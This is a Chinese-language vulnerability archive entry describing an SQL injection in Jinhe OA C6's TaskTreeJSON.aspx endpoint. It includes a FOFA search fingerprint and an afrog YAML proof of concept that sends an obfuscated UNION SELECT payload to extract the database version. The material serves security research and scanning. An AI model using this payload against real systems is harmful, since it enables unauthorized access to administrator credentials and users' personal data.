---
title: 'jinhe-oa-tasktreejson-sqli: 金和OA TaskTreeJSON.aspx SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 金和
product: 金和OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jinhe-oa-tasktreejson-sqli.yaml
biupoc_url: https://poc.biu.life/ti/N5EBWHBC012Q2CAHGMIs41R3lsa9kWbEJx43ogOLAa11bxkNvYFltu6nwLARZtp6OdtuspjUmsOO9FnA8Gj1oF394UaiXGrbB9ySxv6hjOZIyxxptIdqGCN-LOYC
references:
- https://mrxn.net/jswz/jhsoft-TaskTreeJSON-id-sqli.html
- https://www.ddpoc.com/DVB-2025-9372.html
---

# jinhe-oa-tasktreejson-sqli: 金和OA TaskTreeJSON.aspx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/N5EBWHBC012Q2CAHGMIs41R3lsa9kWbEJx43ogOLAa11bxkNvYFltu6nwLARZtp6OdtuspjUmsOO9FnA8Gj1oF394UaiXGrbB9ySxv6hjOZIyxxptIdqGCN-LOYC) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：金和OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

金和网络是专业信息化服务商,为城市监管部门提供了互联网+监管解决方案,为企事业单位提供组织协同OA系统开发平台,电子政务一体化平台,智慧电商平台等服务。金和OA C6 TaskTreeJSON.aspx 接口处存在SQL注入漏洞，攻击者除了可以利用 SQL 注入漏洞获取数据库中的信息（例如，管理员后台密码、站点的用户个人信息）之外，甚至在高权限的情况可向服务器中写入木马，进一步获取服务器系统权限。fofa: app="金和网络-金和OA"

## PoC

```yaml
id: jinhe-oa-tasktreejson-sqli

info:
  name: 金和OA TaskTreeJSON.aspx SQL注入漏洞
  author: AVIC123
  severity: high
  verified: true
  description: |-
    金和网络是专业信息化服务商,为城市监管部门提供了互联网+监管解决方案,为企事业单位提供组织协同OA系统开发平台,电子政务一体化平台,智慧电商平台等服务。金和OA C6 TaskTreeJSON.aspx 接口处存在SQL注入漏洞，攻击者除了可以利用 SQL 注入漏洞获取数据库中的信息（例如，管理员后台密码、站点的用户个人信息）之外，甚至在高权限的情况可向服务器中写入木马，进一步获取服务器系统权限。
    fofa: app="金和网络-金和OA"
  reference:
    - https://cn-sec.com/archives/4333835.html
  tags: jinhe,oa,sqli
  created: 2025/08/06

rules:
  r0:
    request:
      method: POST
      path: /c6/Jhsoft.Web.dailytaskmanage/TaskTreeJSON.aspx/
      headers:
        Content-Type: application/x-www-form-urlencoded
      body: |
        id='/**/UniOn/**/all/**/SelECt/**/NULL,@@verSion,NULL,NULL,NULL,NULL,NULL,NULL,NULL--
    expression: response.status == 200 && "Microsoft SQL Server".bmatches(response.body)

expression: r0()
```

独立文件：[`pocs/2025/2025_jinhe-oa-tasktreejson-sqli-金和oa-tasktreejson-aspx-sql注入漏洞.yaml`](../../pocs/2025/2025_jinhe-oa-tasktreejson-sqli-金和oa-tasktreejson-aspx-sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jinhe-oa-tasktreejson-sqli.yaml
- https://mrxn.net/jswz/jhsoft-TaskTreeJSON-id-sqli.html
- https://www.ddpoc.com/DVB-2025-9372.html
